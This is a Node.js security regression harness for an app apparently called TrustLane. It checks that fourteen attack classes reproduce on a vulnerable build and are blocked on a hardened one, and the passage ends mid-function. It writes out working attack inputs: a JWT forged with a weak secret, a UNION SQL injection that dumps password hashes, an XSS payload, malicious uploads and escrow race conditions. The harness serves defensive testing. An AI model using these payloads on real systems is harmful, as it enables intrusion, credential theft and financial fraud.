#!/usr/bin/env node
// TrustLane Phase 3 regression harness: V01-V14, Chains A-C, availability, and the legitimate flows.
// Runs the SAME requests against either build and asserts the expected outcome for that build:
//   hardened   -> every attack is blocked and every legitimate flow still works
//   vulnerable -> every attack still reproduces (proves backend/ was left unchanged)
//
// Usage (Node 20+, local synthetic data only; start from a FRESHLY seeded database):
//   node poc/verify.js --build hardened   --api http://127.0.0.1:4100 --db postgres://...  --out poc/evidence_hardened.txt
//   node poc/verify.js --build vulnerable --api http://127.0.0.1:4200 --db postgres://...  --out poc/verify_results_vulnerable.txt
//   node poc/verify.js --build hardened   --api ... --only v14    (production rate-limit proof; run on a server with default limits)
// The DB URL is used read-only for reconciliation, except V01's refresh-expiry test, which back-dates one
// refresh token row of a throwaway account to simulate the passage of JWT_REFRESH_TTL.
'use strict';
const fs = require('fs');
const path = require('path');
const { createRequire } = require('module');

const args = Object.fromEntries(process.argv.slice(2).reduce((acc, a, i, arr) => {
  if (a.startsWith('--')) acc.push([a.slice(2), arr[i + 1] && !arr[i + 1].startsWith('--') ? arr[i + 1] : true]);
  return acc;
}, []));
const BUILD = args.build;
if (!['hardened', 'vulnerable'].includes(BUILD)) { console.error('--build hardened|vulnerable required'); process.exit(2); }
const HARD = BUILD === 'hardened';
const BASE = (args.api || 'http://127.0.0.1:4000').replace(/\/$/, '');
const API = BASE + '/api/v1';
const OUT = args.out || null;
const ONLY = args.only || null;
const backendDir = path.join(__dirname, '..', HARD ? 'backend-hardened' : 'backend');
const req2 = createRequire(path.join(backendDir, 'package.json'));
const jwt = req2('jsonwebtoken');
const { Pool } = req2('pg');
const pool = args.db ? new Pool({ connectionString: args.db }) : null;

// ---------------------------------------------------------------- output + assertions
const lines = [];
const results = [];
const log = (s = '') => { lines.push(s); console.log(s); };
const short = (v, n = 400) => { const s = typeof v === 'string' ? v : JSON.stringify(v); return s.length > n ? s.slice(0, n) + '...' : s; };
function check(id, what, ok, detail) {
  results.push({ id, what, ok: !!ok, detail });
  log(`  [${ok ? 'PASS' : 'FAIL'}] ${id}: ${what}${detail ? '  -> ' + detail : ''}`);
}
// expectation helper: (hardened expectation, vulnerable expectation)
const exp = (h, v) => (HARD ? h : v);

// ---------------------------------------------------------------- HTTP
async function call(method, p, { token, body, headers = {}, csrf = true, raw = false, form } = {}) {
  const h = { ...headers };
  if (token) h.Authorization = 'Bearer ' + token;
  if (csrf && method !== 'GET') h['X-Requested-With'] = 'TrustLaneApp';
  let payload;
  if (form) payload = form;
  else if (body !== undefined) { h['Content-Type'] = 'application/json'; payload = typeof body === 'string' ? body : JSON.stringify(body); }
  const url = p.startsWith('http') ? p : API + p;
  try {
    const r = await fetch(url, { method, headers: h, body: payload });
    const text = await r.text();
    let json = null; try { json = JSON.parse(text); } catch (e) { /* not json */ }
    return { status: r.status, json, text, headers: r.headers };
  } catch (e) {
    return { status: 0, json: null, text: 'CONNECTION FAILED: ' + (e.cause?.code || e.message), headers: new Headers() };
  }
}
const get = (p, o) => call('GET', p, o);
const post = (p, o) => call('POST', p, o);
const patch = (p, o) => call('PATCH', p, o);
const show = (r) => `HTTP ${r.status} ${short(r.json ?? r.text, 300)}`;

const PW = 'Password123!';
async function login(email, password = PW) {
  const r = await post('/auth/login', { body: { email, password }, csrf: false });
  return r.json?.accessToken || null;
}
const RUN = Date.now().toString(36);
let regCount = 0;
async function registerAndLogin(prefix, role) {
  const email = `${prefix}-${RUN}-${++regCount}@trustlane.test`;
  await post('/auth/register', { body: { email, password: PW, fullName: `${prefix} ${role}`, role }, csrf: false });
  const token = await login(email);
  const me = await get('/me', { token });
  return { email, token, id: me.json?.id };
}
const balance = async (token) => (await get('/wallet', { token })).json?.balanceCents;
const health = async () => (await call('GET', BASE + '/health')).status;
const sleep = (ms) => new Promise((r) => setTimeout(r, ms));

// ---------------------------------------------------------------- tests
const T = {};
let openingBalances = null;

async function snapshotBalances() {
  if (!pool) return;
  const r = await pool.query('SELECT id, balance_cents FROM wallets');
  openingBalances = new Map(r.rows.map((w) => [w.id, Number(w.balance_cents)]));
}

T.avail = async (tok) => {
  log('=== AVAILABILITY: non-numeric / out-of-range :id must not crash the process ===');
  for (const p of ['/jobs/abc', '/contracts/abc', '/users/abc', '/jobs/1.5', '/jobs/-1', '/jobs/99999999999', '/files/abc/meta', '/disputes/abc/evidence', '/agencies/abc/wallet']) {
    const r = await get(p, { token: tok.CLIENT1 });
    log(`  GET ${p} -> ${show(r)}`);
    if (HARD) check('AVAIL', `GET ${p} returns 400`, r.status === 400, `HTTP ${r.status}`);
    else if (r.status === 0) break;
  }
  await sleep(500);
  const h = await health();
  log(`  GET /health after the bad requests -> HTTP ${h}`);
  check('AVAIL', exp('process still up after bad ids (/health 200)', 'vulnerable process crashed (no response) - bug reproduced'), exp(h === 200, h === 0), `HTTP ${h}`);
};

T.v01 = async (tok) => {
  log('=== V01: weak secret / logout / refresh-token lifetime ===');
  const forged = jwt.sign({ sub: '1', role: 'admin', agencyId: null, tv: 1 }, 'trustlane123');
  const r1 = await get('/admin/users', { token: forged });
  log(`  forged admin token (secret 'trustlane123') on GET /admin/users -> ${show(r1, 120)}`);
  check('V01', 'token forged with the old weak secret', exp(r1.status === 401, r1.status === 200), `HTTP ${r1.status}`);

  const victim = await registerAndLogin('v01', 'client');
  await post('/auth/logout', { token: victim.token });
  const r2 = await get('/me', { token: victim.token });
  log(`  logout then replay the same access token -> ${show(r2)}`);
  check('V01', 'access token replayed after logout', exp(r2.status === 401, r2.status === 200), `HTTP ${r2.status}`);

  const l = await post('/auth/login', { body: { email: victim.email, password: PW }, csrf: false });
  const rt = l.json?.refreshToken;
  const a = await post('/auth/refresh', { body: { refreshToken: rt } });
  const b = await post('/auth/refresh', { body: { refreshToken: rt } });
  log(`  refresh with token -> HTTP ${a.status}; reuse SAME refresh token -> HTTP ${b.status}`);
  check('V01', 'refresh token is single-use', exp(a.status === 200 && b.status === 401, a.status === 200 && b.status === 200), `${a.status}/${b.status}`);

  if (HARD && pool) {
    const crypto = require('crypto');
    const next = a.json?.refreshToken;
    const hash = crypto.createHash('sha256').update(next).digest('hex');
    const row = await pool.query(`SELECT round(extract(epoch FROM (expires_at - created_at))/86400) AS days FROM refresh_tokens WHERE token = $1`, [hash]);
    log(`  new refresh token stored with expires_at = created_at + ${row.rows[0]?.days} days (JWT_REFRESH_TTL)`);
    check('V01', 'refresh token row carries expires_at from JWT_REFRESH_TTL', row.rowCount === 1 && row.rows[0].days !== null, `${row.rows[0]?.days} days`);
    await pool.query(`UPDATE refresh_tokens SET created_at = now() - interval '31 days', expires_at = now() - interval '1 day' WHERE token = $1`, [hash]);
    const c = await post('/auth/refresh', { body: { refreshToken: next } });
    log(`  same token after back-dating it past its expiry -> ${show(c)}`);
    check('V01', 'expired refresh token rejected', c.status === 401, `HTTP ${c.status}`);
  } else if (!HARD) {
    log('  (vulnerable build has no refresh_tokens.expires_at column - tokens never expire)');
  }
};

T.v02 = async () => {
  log('=== V02: reset token exposure + account enumeration ===');
  const f = await post('/auth/forgot', { body: { email: 'client2@trustlane.test' } });
  log(`  forgot-password response -> ${show(f)}`);
  check('V02', 'reset token not returned in the response', exp(f.status === 200 && !('devResetToken' in (f.json || {})), !!f.json?.devResetToken), short(f.json));

  const regBody = (email) => ({ email, password: PW, fullName: 'Enum Probe', role: 'client' });
  const existing = await post('/auth/register', { body: regBody('client1@trustlane.test'), csrf: false });
  const fresh = await post('/auth/register', { body: regBody(`enum-${RUN}@trustlane.test`), csrf: false });
  log(`  register EXISTING email -> ${show(existing)}`);
  log(`  register NEW email      -> ${show(fresh)}`);
  const same = existing.status === fresh.status && existing.text === fresh.text;
  check('V02', 'register response identical for existing vs new email', exp(same, !same), same ? 'identical' : 'different');

  const unk = await post('/auth/login', { body: { email: `nobody-${RUN}@trustlane.test`, password: 'x' }, csrf: false });
  const bad = await post('/auth/login', { body: { email: 'client1@trustlane.test', password: 'wrong-password' }, csrf: false });
  log(`  login unknown email -> ${show(unk)};  login wrong password -> ${show(bad)}`);
  const sameMsg = unk.status === bad.status && unk.text === bad.text;
  check('V02', 'login error identical for unknown email vs wrong password', exp(sameMsg, !sameMsg), sameMsg ? 'identical' : 'different');

  const time = async (email) => { const t = process.hrtime.bigint(); await post('/auth/login', { body: { email, password: 'wrong-password' }, csrf: false }); return Number(process.hrtime.bigint() - t) / 1e6; };
  const med = (a) => a.sort((x, y) => x - y)[Math.floor(a.length / 2)];
  const tu = []; const tk = [];
  for (let i = 0; i < 5; i++) { tu.push(await time(`nobody-${RUN}-${i}@trustlane.test`)); tk.push(await time('client1@trustlane.test')); }
  const mu = med(tu); const mk = med(tk); const ratio = mu / mk;
  log(`  login timing (median of 5): unknown email ${mu.toFixed(0)} ms vs known email+wrong password ${mk.toFixed(0)} ms (ratio ${ratio.toFixed(2)})`);
  check('V02', 'login timing similar for unknown vs known email (ratio 0.5-2.0)', exp(ratio > 0.5 && ratio < 2.0, ratio < 0.5), `ratio ${ratio.toFixed(2)}`);
};

T.v03 = async (tok, ctx) => {
  log('=== V03: object-level authorisation (BOLA) incl. requireParty on write routes ===');
  const r = await get('/contracts/1', { token: tok.FREE2 });
  log(`  Freelancer2 (not a party) GET /contracts/1 -> ${show(r, 150)}`);
  check('V03', 'non-party reads contract 1', exp(r.status === 403, r.status === 200), `HTTP ${r.status}`);
  const m = await post('/contracts/1/messages', { token: tok.FREE2, body: { body: 'non-party message' } });
  log(`  Freelancer2 POST /contracts/1/messages -> ${show(m)}`);
  check('V03', 'non-party posts a message', exp(m.status === 403, m.status === 201), `HTTP ${m.status}`);
  const ev = await post('/disputes/1/evidence', { token: tok.FREE2, body: { note: 'non-party evidence' } });
  log(`  Freelancer2 POST /disputes/1/evidence -> ${show(ev)}`);
  check('V03', 'non-party adds dispute evidence', exp(ev.status === 403, ev.status === 201), `HTTP ${ev.status}`);
  // a FUNDED milestone of Client1, used by the non-party dispute and refund probes
  const ms = await post('/contracts/1/milestones', { token: tok.CLIENT1, body: { title: 'V03 probe', amountCents: 5000 } });
  await post(`/milestones/${ms.json.id}/fund`, { token: tok.CLIENT1 });
  ctx.v03ms = ms.json.id;
  const d = await post(`/disputes/milestones/${ms.json.id}/dispute`, { token: tok.FREE2, body: { reason: 'non-party dispute' } });
  log(`  Freelancer2 POST /disputes/milestones/${ms.json.id}/dispute (Client1's FUNDED milestone) -> ${show(d)}`);
  check('V03', 'non-party opens a dispute', exp(d.status === 403, d.status === 201), `HTTP ${d.status}`);
  const rf = await post(`/milestones/${ms.json.id}/refund`, { token: tok.CLIENT2, body: {} });
  log(`  Client2 (not a party) POST /milestones/${ms.json.id}/refund -> ${show(rf)}`);
  check('V03', "another client force-refunds Client1's milestone", exp(rf.status === 403, rf.status === 200), `HTTP ${rf.status}`);
  // legitimate parties still work
  const m2 = await post('/contracts/1/messages', { token: tok.CLIENT1, body: { body: 'party message from client1' } });
  const m3 = await post('/contracts/1/messages', { token: tok.FREE1, body: { body: 'party message from free1' } });
  const ev2 = await post('/disputes/1/evidence', { token: tok.FREE1, body: { note: 'party evidence from free1' } });
  log(`  parties: client1 message ${m2.status}, free1 message ${m3.status}, free1 evidence on dispute 1 ${ev2.status}`);
  check('V03', 'contract parties can still message and add evidence', m2.status === 201 && m3.status === 201 && ev2.status === 201, `${m2.status}/${m3.status}/${ev2.status}`);
};

T.v04 = async (tok) => {
  log('=== V04: function-level authorisation (BFLA) ===');
  const r = await patch('/admin/fees', { token: tok.FREE2, body: { feeBps: 9000 } });
  log(`  Freelancer2 PATCH /admin/fees {feeBps:9000} -> ${show(r)}`);
  check('V04', 'non-admin changes the platform fee', exp(r.status === 403, r.status === 200), `HTTP ${r.status}`);
  if (!HARD) await patch('/admin/fees', { token: tok.FREE2, body: { feeBps: 1000 } }); // restore 10% so later numbers compare
};

T.v05 = async (tok) => {
  log('=== V05: context-based access control ===');
  const w = await get('/agencies/1/wallet', { token: tok.MGR2 });
  log(`  Manager2 GET /agencies/1/wallet -> ${show(w)}`);
  check('V05', "manager reads a rival agency's wallet", exp(w.status === 403, w.status === 200), `HTTP ${w.status}`);
  const e = await get('/disputes/1/evidence', { token: tok.ARB2 });
  log(`  Arbitrator2 (unassigned) GET /disputes/1/evidence -> ${show(e, 160)}`);
  check('V05', 'unassigned arbitrator reads dispute evidence', exp(e.status === 403, e.status === 200), `HTTP ${e.status}`);
  const c = await get('/contracts/1/messages', { token: tok.ARB2 });
  log(`  Arbitrator2 (no dispute on contract 1) GET /contracts/1/messages -> HTTP ${c.status}`);
  check('V05', 'unassigned arbitrator reads contract chat', exp(c.status === 403, c.status === 200), `HTTP ${c.status}`);
  const a = await get('/disputes/1/evidence', { token: tok.ARB1 });
  check('V05', 'assigned arbitrator can still read its evidence', a.status === 200, `HTTP ${a.status}`);
};

T.v06 = async (tok) => {
  log('=== V06: mass assignment + excessive data exposure ===');
  const u = await registerAndLogin('v06', 'freelancer');
  const r = await patch('/me', { token: u.token, body: { role: 'admin' } });
  log(`  fresh freelancer PATCH /me {role:admin} -> ${show(r)}`);
  check('V06', 'self-promotion via PATCH /me', exp(r.status === 400, r.status === 200 && r.json?.role === 'admin'), `HTTP ${r.status}`);
  const x = await get('/users/2', { token: tok.FREE2 });
  log(`  GET /users/2 -> ${show(x, 200)}`);
  check('V06', 'GET /users/:id leaks password_hash', exp(x.status === 200 && !('password_hash' in (x.json || {})), 'password_hash' in (x.json || {})), Object.keys(x.json || {}).join(','));
  const ok = await patch('/me', { token: u.token, body: { bio: 'legit bio' } });
  check('V06', 'legitimate profile update still works', ok.status === 200, `HTTP ${ok.status}`);
};

T.v07 = async (tok) => {
  log('=== V07: SQL injection in job search ===');
  const payload = "x' UNION SELECT id, 0, 'user', email, password_hash, 0, role::text, created_at FROM users--";
  const r = await get('/jobs?category=' + encodeURIComponent(payload), { token: tok.CLIENT1 });
  const dumped = Array.isArray(r.json) ? r.json.filter((x) => String(x.category || '').startsWith('$2')).length : 0;
  log(`  UNION payload -> HTTP ${r.status}, rows ${Array.isArray(r.json) ? r.json.length : '-'}, bcrypt hashes leaked: ${dumped}`);
  check('V07', 'UNION-based dump of users table', exp(r.status === 200 && dumped === 0, dumped > 0), `${dumped} hashes`);
  const ok = await get('/jobs?q=API', { token: tok.CLIENT1 });
  check('V07', 'normal search still works', ok.status === 200 && Array.isArray(ok.json) && ok.json.length >= 1, `${ok.json?.length} rows`);
};

T.v08 = async (tok) => {
  log('=== V08: stored XSS + security headers + plain-text round trip ===');
  const r = await post('/contracts/1/messages', { token: tok.FREE1, body: { body: '<img src=x onerror="fetch(0)">hi' } });
  log(`  POST <img src=x onerror=...>hi -> ${show(r)}`);
  check('V08', 'markup/event handler stored', exp(r.status === 201 && !/[<>]|onerror/.test(r.json?.body || ''), /onerror/.test(r.json?.body || '')), short(r.json?.body));
  const plain = 'Price: 5 < 7 && 9 > 3, "Tom & Jerry" it\'s fine';
  const p = await post('/contracts/1/messages', { token: tok.CLIENT1, body: { body: plain } });
  const back = (await get('/contracts/1/messages', { token: tok.CLIENT1 })).json?.find((m) => m.id === p.json?.id);
  log(`  plain text in : ${plain}`);
  log(`  plain text out: ${back?.body}${HARD ? '   | body_html: ' + back?.body_html : ''}`);
  check('V08', 'characters < > & " \' round-trip unchanged', back?.body === plain, back?.body === plain ? 'identical' : 'changed');
  if (HARD) check('V08', 'body_html is HTML-encoded on output', back?.body_html === plain.replace(/&/g, '&amp;').replace(/</g, '&lt;').replace(/>/g, '&gt;').replace(/"/g, '&quot;').replace(/'/g, '&#39;'), short(back?.body_html));
  const h = await get('/me', { token: tok.CLIENT1 });
  const csp = h.headers.get('content-security-policy');
  log(`  Content-Security-Policy: ${csp}`);
  log(`  X-Content-Type-Options: ${h.headers.get('x-content-type-options')}  X-Frame-Options: ${h.headers.get('x-frame-options')}  Strict-Transport-Security: ${h.headers.get('strict-transport-security')}`);
  check('V08', 'helmet security headers incl. CSP present', exp(!!csp && csp.includes("default-src 'none'") && h.headers.get('x-content-type-options') === 'nosniff', !csp), csp || 'none');
};

T.v09v10 = async (tok) => {
  log('=== V09 / V10: CSRF header + CORS ===');
  const c = await post('/wallet/promo/redeem', { token: tok.CLIENT1, body: { code: 'NO-SUCH-CODE' }, csrf: false });
  log(`  state-changing POST without X-Requested-With -> ${show(c)}`);
  check('V09', 'POST without anti-CSRF header is processed', exp(c.status === 403, c.status !== 403), `HTTP ${c.status}`);
  const e = await get('/me', { token: tok.CLIENT1, headers: { Origin: 'https://evil.example' } });
  log(`  GET /me with Origin: https://evil.example -> HTTP ${e.status}, ACAO=${e.headers.get('access-control-allow-origin')}, ACAC=${e.headers.get('access-control-allow-credentials')}, body ${short(e.json ?? e.text, 80)}`);
  check('V10', 'disallowed Origin', exp(e.status === 403 && !e.headers.get('access-control-allow-origin'), e.headers.get('access-control-allow-origin') === 'https://evil.example'), `HTTP ${e.status}`);
  const pf = await call('OPTIONS', API + '/me', { headers: { Origin: 'https://evil.example', 'Access-Control-Request-Method': 'GET' } });
  log(`  preflight OPTIONS from evil origin -> HTTP ${pf.status}`);
  if (HARD) check('V10', 'disallowed preflight returns 403 (not 500)', pf.status === 403, `HTTP ${pf.status}`);
  const ok = await get('/me', { token: tok.CLIENT1, headers: { Origin: 'http://localhost:5173' } });
  log(`  GET /me with allowed Origin http://localhost:5173 -> HTTP ${ok.status}, ACAO=${ok.headers.get('access-control-allow-origin')}`);
  check('V10', 'allow-listed origin still works', ok.status === 200 && ok.headers.get('access-control-allow-origin') === 'http://localhost:5173', `HTTP ${ok.status}`);
};

const PNG = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAQAAAC1HAwCAAAAC0lEQVR42mNk+A8AAQUBAScY42YAAAAASUVORK5CYII=', 'base64');
async function upload(token, ms, name, buf, type) {
  const fd = new FormData();
  fd.append('file', new Blob([buf], { type }), name);
  return post(`/files/milestones/${ms}/files`, { token, form: fd });
}
T.v11 = async (tok) => {
  log('=== V11: file upload ===');
  const r = await upload(tok.CLIENT1, 1, 'evil.php', Buffer.from('<?php echo "pwned"; ?>\n'), 'image/png');
  log(`  upload evil.php (claimed image/png) -> ${show(r)}`);
  check('V11', 'PHP file accepted', exp(r.status === 415, r.status === 201), `HTTP ${r.status}`);
  const t = await upload(tok.CLIENT1, 1, '../../evil-traversal.html', Buffer.from('<script>alert(1)</script>'), 'text/html');
  log(`  upload ../../evil-traversal.html -> ${show(t)}`);
  check('V11', 'HTML file with traversal name accepted', exp(t.status === 415, t.status === 201), `HTTP ${t.status}`);
  const g = await upload(tok.CLIENT1, 1, 'real.png', PNG, 'image/png');
  log(`  upload real.png -> ${show(g)}`);
  check('LEGIT', 'upload a real PNG deliverable', g.status === 201, `HTTP ${g.status}`);
  if (HARD) {
    check('V11', 'server storage path not returned to the client', g.json && !('stored_path' in g.json), Object.keys(g.json || {}).join(','));
    const d = await get(`/files/${g.json.id}`, { token: tok.FREE1 });
    log(`  party downloads it -> HTTP ${d.status}, Content-Disposition: ${d.headers.get('content-disposition')}`);
    check('LEGIT', 'contract party downloads the deliverable', d.status === 200, `HTTP ${d.status}`);
    const n = await get(`/files/${g.json.id}`, { token: tok.FREE2 });
    check('V03', 'non-party downloads the deliverable', n.status === 403, `HTTP ${n.status}`);
    const big = await upload(tok.CLIENT1, 1, 'big.png', Buffer.concat([PNG, Buffer.alloc(11 * 1024 * 1024)]), 'image/png');
    log(`  upload an 11 MB file -> ${show(big)}`);
    check('V11', 'oversized upload refused with 413 (not 500)', big.status === 413, `HTTP ${big.status}`);
  }
};

async function concurrentRelease(token, ms, n) {
  const rs = await Promise.all(Array.from({ length: n }, () => post(`/milestones/${ms}/release`, { token })));
  return rs;
}
T.v12 = async (tok, ctx) => {
  log('=== V12: escrow race, double-accept, release->dispute->refund double spend ===');
  for (const [s, t] of [['fund', tok.CLIENT1], ['submit', tok.FREE1], ['approve', tok.CLIENT1]]) {
    const r = await post(`/milestones/2/${s}`, { token: t });
    log(`  milestone 2 ${s} -> ${show(r)}`);
  }
  const fb = await balance(tok.FREE1);
  const rs = await concurrentRelease(tok.CLIENT1, 2, 8);
  const ok = rs.filter((r) => r.status === 200).length;
  rs.forEach((r, i) => log(`  release attempt ${i + 1}: ${show(r)}`));
  const fa = await balance(tok.FREE1);
  log(`  freelancer balance ${fb} -> ${fa} after 8 concurrent releases (one release = 72000)`);
  check('V12', '8 concurrent releases of one milestone', exp(ok === 1 && fa - fb === 72000, fa - fb > 72000), `${ok} succeeded, credited ${fa - fb}`);

  const cb = await balance(tok.CLIENT1);
  const d = await post('/disputes/milestones/2/dispute', { token: tok.CLIENT1, body: { reason: 'disputing an already-paid milestone' } });
  log(`  client1 disputes RELEASED milestone 2 -> ${show(d)}`);
  check('V12', 'dispute on a RELEASED milestone', exp(d.status === 409, d.status === 201), `HTTP ${d.status}`);
  const rf = await post('/milestones/2/refund', { token: tok.CLIENT1 });
  log(`  client1 refunds milestone 2 -> ${show(rf)}`);
  const ca = await balance(tok.CLIENT1);
  check('V12', 'refund of an already-released milestone (double spend)', exp(rf.status === 409 && ca === cb, rf.status === 200 && ca - cb === 80000), `HTTP ${rf.status}, client +${ca - cb}`);

  // double accept
  const job = await post('/jobs', { token: tok.CLIENT2, body: { title: 'Race test job', description: 'x', category: 'web', budgetCents: 50000 } });
  const prop = await post(`/jobs/${job.json.id}/proposals`, { token: tok.FREE2, body: { coverLetter: 'ok', priceCents: 50000 } });
  const [a1, a2] = await Promise.all([post(`/proposals/${prop.json.id}/accept`, { token: tok.CLIENT2 }), post(`/proposals/${prop.json.id}/accept`, { token: tok.CLIENT2 })]);
  log(`  two concurrent accepts of proposal ${prop.json.id} -> HTTP ${a1.status} / HTTP ${a2.status}`);
  const created = [a1, a2].filter((r) => r.status === 201).length;
  check('V12', 'one proposal accepted twice (duplicate contract)', exp(created === 1, created === 2), `${created} contracts`);

  // refund from SUBMITTED is not a client self-help path any more
  const ms = await post('/contracts/1/milestones', { token: tok.CLIENT1, body: { title: 'submitted-refund probe', amountCents: 4000 } });
  await post(`/milestones/${ms.json.id}/fund`, { token: tok.CLIENT1 });
  await post(`/milestones/${ms.json.id}/submit`, { token: tok.FREE1 });
  const sr = await post(`/milestones/${ms.json.id}/refund`, { token: tok.CLIENT1 });
  log(`  client refunds a SUBMITTED milestone -> ${show(sr)}`);
  if (HARD) check('V12', 'client cannot self-refund delivered (SUBMITTED) work', sr.status === 409, `HTTP ${sr.status}`);
  if (HARD && ctx.v03ms) {
    const fr = await post(`/milestones/${ctx.v03ms}/refund`, { token: tok.CLIENT1 });
    log(`  client refunds own FUNDED (undelivered) milestone ${ctx.v03ms} -> ${show(fr)}`);
    check('LEGIT', 'client refunds own FUNDED milestone', fr.status === 200, `HTTP ${fr.status}`);
  }
};

T.disputes = async (tok) => {
  log('=== M7 / V03 / V12: dispute lifecycle by a party (assignment, evidence, resolution) ===');
  const ms = await post('/contracts/1/milestones', { token: tok.CLIENT1, body: { title: 'dispute flow', amountCents: 6000 } });
  await post(`/milestones/${ms.json.id}/fund`, { token: tok.CLIENT1 });
  const d = await post(`/disputes/milestones/${ms.json.id}/dispute`, { token: tok.FREE1, body: { reason: 'client unresponsive' } });
  log(`  free1 (party) opens dispute on FUNDED milestone ${ms.json.id} -> ${show(d)}`);
  check('LEGIT', 'party opens a dispute on a FUNDED milestone', d.status === 201, `HTTP ${d.status}`);
  check('M7', 'new dispute has an arbitrator assigned', exp(d.json?.arbitrator_id != null, d.json?.arbitrator_id == null), `arbitrator_id=${d.json?.arbitrator_id}`);
  const again = await post(`/disputes/milestones/${ms.json.id}/dispute`, { token: tok.CLIENT1, body: { reason: 'second dispute' } });
  if (HARD) check('V12', 'second dispute on an already DISPUTED milestone', again.status === 409, `HTTP ${again.status}`);
  if (!HARD) return;
  const arbEmail = { 8: 'arb1@trustlane.test', 9: 'arb2@trustlane.test' }[d.json.arbitrator_id];
  const arbTok = await login(arbEmail);
  const otherTok = arbEmail === 'arb1@trustlane.test' ? tok.ARB2 : tok.ARB1;
  const ev = await post(`/disputes/${d.json.id}/evidence`, { token: tok.CLIENT1, body: { note: 'client side of the story' } });
  check('LEGIT', 'party adds evidence', ev.status === 201, `HTTP ${ev.status}`);
  const rd = await get(`/disputes/${d.json.id}/evidence`, { token: arbTok });
  check('M7', 'assigned (non-admin) arbitrator reads evidence', rd.status === 200, `HTTP ${rd.status}`);
  const chat = await get('/contracts/1/messages', { token: arbTok });
  check('M7', 'assigned arbitrator can read the disputed contract chat', chat.status === 200, `HTTP ${chat.status}`);
  const wrong = await post(`/disputes/${d.json.id}/resolve`, { token: otherTok, body: { resolution: 'x', outcome: 'refund' } });
  check('V05', 'other arbitrator resolves it', wrong.status === 403, `HTTP ${wrong.status}`);
  const cb = await balance(tok.CLIENT1);
  const res = await post(`/disputes/${d.json.id}/resolve`, { token: arbTok, body: { resolution: 'work not started; refund client', outcome: 'refund' } });
  const ca = await balance(tok.CLIENT1);
  log(`  assigned arbitrator resolves with outcome=refund -> ${show(res)}; client balance +${ca - cb}`);
  check('M7', 'assigned arbitrator resolves; escrow refunded exactly once', res.status === 200 && ca - cb === 6000, `HTTP ${res.status}, +${ca - cb}`);
  const res2 = await post(`/disputes/${d.json.id}/resolve`, { token: arbTok, body: { resolution: 'again', outcome: 'refund' } });
  check('V12', 'resolving the same dispute twice', res2.status === 409, `HTTP ${res2.status}`);
  const rf = await post(`/milestones/${ms.json.id}/refund`, { token: tok.CLIENT1 });
  check('V12', 'client refunds after arbitrator already refunded', rf.status === 409, `HTTP ${rf.status}`);

  // admin assignment endpoint
  const ms2 = await post('/contracts/1/milestones', { token: tok.CLIENT1, body: { title: 'admin-assign flow', amountCents: 1000 } });
  await post(`/milestones/${ms2.json.id}/fund`, { token: tok.CLIENT1 });
  const d2 = await post(`/disputes/milestones/${ms2.json.id}/dispute`, { token: tok.CLIENT1, body: { reason: 'quality' } });
  const target = d2.json.arbitrator_id === 8 ? 9 : 8;
  const asg = await patch(`/admin/disputes/${d2.json.id}/arbitrator`, { token: tok.ADMIN, body: { arbitratorId: target } });
  log(`  admin reassigns dispute ${d2.json.id} to arbitrator ${target} -> ${show(asg)}`);
  check('M7', 'admin can (re)assign an arbitrator', asg.status === 200 && asg.json?.arbitrator_id === target, `HTTP ${asg.status}`);
  const bad = await patch(`/admin/disputes/${d2.json.id}/arbitrator`, { token: tok.ADMIN, body: { arbitratorId: 2 } });
  check('M7', 'assigning a non-arbitrator is refused', bad.status === 400, `HTTP ${bad.status}`);
  const nonAdmin = await patch(`/admin/disputes/${d2.json.id}/arbitrator`, { token: tok.ARB1, body: { arbitratorId: 8 } });
  check('V04', 'non-admin cannot assign arbitrators', nonAdmin.status === 403, `HTTP ${nonAdmin.status}`);
};

T.v13 = async (tok) => {
  log('=== V13: negative transfer + promo redemption ===');
  const b = await balance(tok.CLIENT1);
  const t = await post('/wallet/transfer', { token: tok.CLIENT1, body: { toUserId: 3, amountCents: -500000 } });
  const a = await balance(tok.CLIENT1);
  log(`  Client1 transfers -500000 to Client2 -> ${show(t)}; Client1 balance ${b} -> ${a}`);
  check('V13', 'negative transfer creates money', exp(t.status === 400 && a === b, a > b), `HTTP ${t.status}`);
  const pb = await balance(tok.FREE2);
  const codes = [];
  for (let i = 0; i < 3; i++) {
    const r = await post('/wallet/promo/redeem', { token: tok.FREE2, body: { code: 'WELCOME10' } });
    codes.push(r.status);
    log(`  redeem WELCOME10 #${i + 1} -> ${show(r)}`);
  }
  const pa = await balance(tok.FREE2);
  check('V13', 'same promo redeemed 3 times by one user', exp(codes.join() === '200,409,409' && pa - pb === 1000, codes.join() === '200,200,200'), `${codes.join(',')}, credited ${pa - pb}`);
  const cb = await balance(tok.FREE1);
  const rs = await Promise.all(Array.from({ length: 6 }, () => post('/wallet/promo/redeem', { token: tok.FREE1, body: { code: 'WELCOME10' } })));
  const ca = await balance(tok.FREE1);
  const ok = rs.filter((r) => r.status === 200).length;
  log(`  6 CONCURRENT redemptions by Freelancer1 -> ${rs.map((r) => r.status).join(',')}; credited ${ca - cb}`);
  check('V13', '6 concurrent redemptions by one user', exp(ok === 1 && ca - cb === 1000, ok > 1), `${ok} succeeded`);
  const good = await post('/wallet/transfer', { token: tok.CLIENT1, body: { toUserId: 3, amountCents: 100 } });
  check('LEGIT', 'positive transfer still works', good.status === 200, `HTTP ${good.status}`);
};

T.withdraw = async (tok) => {
  log('=== LEDGER: withdrawal writes a ledger row ===');
  const r = await post('/wallet/withdrawals', { token: tok.CLIENT1, body: { amountCents: 1000 } });
  log(`  Client1 withdraws 1000 -> ${show(r)}`);
  check('LEGIT', 'withdrawal', r.status === 201, `HTTP ${r.status}`);
  const w = await get('/wallet', { token: tok.CLIENT1 });
  const row = (w.json?.ledger || []).find((l) => l.ref === `withdrawal:${r.json?.id}`);
  log(`  matching ledger row: ${short(row || 'none')}`);
  check('LEDGER', 'withdrawal has a matching ledger row', exp(!!row && Number(row.amount_cents) === -1000, !row), row ? 'present' : 'missing');
};

async function reconcile(label) {
  if (!pool || !openingBalances) return;
  const r = await pool.query(`SELECT w.id, w.balance_cents, COALESCE(SUM(l.amount_cents),0) AS ledger
                                FROM wallets w LEFT JOIN ledger_entries l ON l.wallet_id = w.id GROUP BY w.id ORDER BY w.id`);
  const bad = r.rows.filter((w) => Number(w.balance_cents) - (openingBalances.get(w.id) || 0) !== Number(w.ledger));
  log(`  reconciliation (${label}): ${r.rows.length} wallets, ${bad.length} where balance change != SUM(ledger)` +
    (bad.length ? ': ' + bad.map((w) => `wallet ${w.id} moved ${Number(w.balance_cents) - (openingBalances.get(w.id) || 0)} but ledger says ${w.ledger}`).join('; ') : ''));
